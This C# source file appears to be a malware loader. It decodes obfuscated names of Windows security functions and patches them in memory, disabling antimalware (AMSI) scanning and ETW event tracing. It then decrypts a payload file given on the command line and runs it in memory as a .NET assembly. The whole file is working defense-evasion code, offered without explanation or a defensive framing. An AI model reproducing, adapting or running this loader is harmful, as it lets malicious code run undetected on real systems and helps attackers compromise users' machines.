using System;
using System.Collections.Generic;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;

internal static class Program
{
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr LoadLibrary(string name);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr module, string name);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool VirtualProtect(IntPtr address, UIntPtr size, uint newProtect, out uint oldProtect);

    private static string Dec(string b64, string key)
    {
        byte[] data = Convert.FromBase64String(b64);
        byte[] kb = Encoding.UTF8.GetBytes(key);
        for (int i = 0; i < data.Length; i++)
            data[i] = (byte)(data[i] ^ kb[i % kb.Length]);
        return Encoding.UTF8.GetString(data);
    }

    private static void PatchBytes(string library, string function, byte[] patch)
    {
        IntPtr h = LoadLibrary(library);
        if (h == IntPtr.Zero) return;
        IntPtr p = GetProcAddress(h, function);
        if (p == IntPtr.Zero) return;
        uint old;
        if (VirtualProtect(p, (UIntPtr)patch.Length, 0x40, out old))
        {
            Marshal.Copy(patch, 0, p, patch.Length);
            VirtualProtect(p, (UIntPtr)patch.Length, old, out old);
        }
    }

    private static void PatchDefenses()
    {
        string amsiLib = Dec("JAEWCloWAwE=", "ElectromobilePegmatize");
        string amsiFn = Dec("BwQRGzoPDQsmJQkKHAE=", "FibrilledPolysalicylide");
        PatchBytes(amsiLib, amsiFn, new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 });

        string ntdll = Dec("PR0ACR5BHBUA", "SideroxylonUnclog");
        string etw = Dec("CAEULBoECR05HRwHJg==", "MucilaginousCytoblast");
        PatchBytes(ntdll, etw, new byte[] { 0x31, 0xC0, 0xC3 });
    }

    private static byte[] Decrypt(byte[] data, byte[] key)
    {
        byte[] outp = new byte[data.Length];
        for (int i = 0; i < data.Length; i++)
            outp[i] = (byte)(data[i] ^ key[i % key.Length]);
        return outp;
    }

    private static int Main(string[] args)
    {
        string payload = "";
        string key = "";
        string log = "";
        var pargs = new List<string>();
        for (int i = 0; i < args.Length; i++)
        {
            string a = args[i].ToLowerInvariant();
            if (a == "-payload" && i + 1 < args.Length) payload = args[++i];
            else if (a == "-key" && i + 1 < args.Length) key = args[++i];
            else if (a == "-log" && i + 1 < args.Length) log = args[++i];
            else if (a == "-args")
            {
                for (int j = i + 1; j < args.Length; j++) pargs.Add(args[j]);
                break;
            }
        }
        StreamWriter sw = null;
        int code = 1;
        try
        {
            if (log != "") sw = new StreamWriter(log, false, new UTF8Encoding(false)) { AutoFlush = true };
            PatchDefenses();
            byte[] enc = File.ReadAllBytes(payload);
            byte[] data = Decrypt(enc, Encoding.UTF8.GetBytes(key));
            Assembly asm = Assembly.Load(data);
            if (sw != null) { Console.SetOut(sw); Console.SetError(sw); }
            if (asm.EntryPoint != null)
            {
                object[] invokeArgs = pargs.Count > 0 ? new object[] { pargs.ToArray() } : null;
                asm.EntryPoint.Invoke(null, invokeArgs);
            }
            code = 0;
        }
        catch (Exception ex)
        {
            try
            {
                if (sw != null) { sw.WriteLine("ERROR: " + ex.ToString()); sw.Flush(); }
            }
            catch { }
            code = 1;
        }
        finally
        {
            try { if (sw != null) { sw.Flush(); sw.Dispose(); } } catch { }
        }
        return code;
    }
}
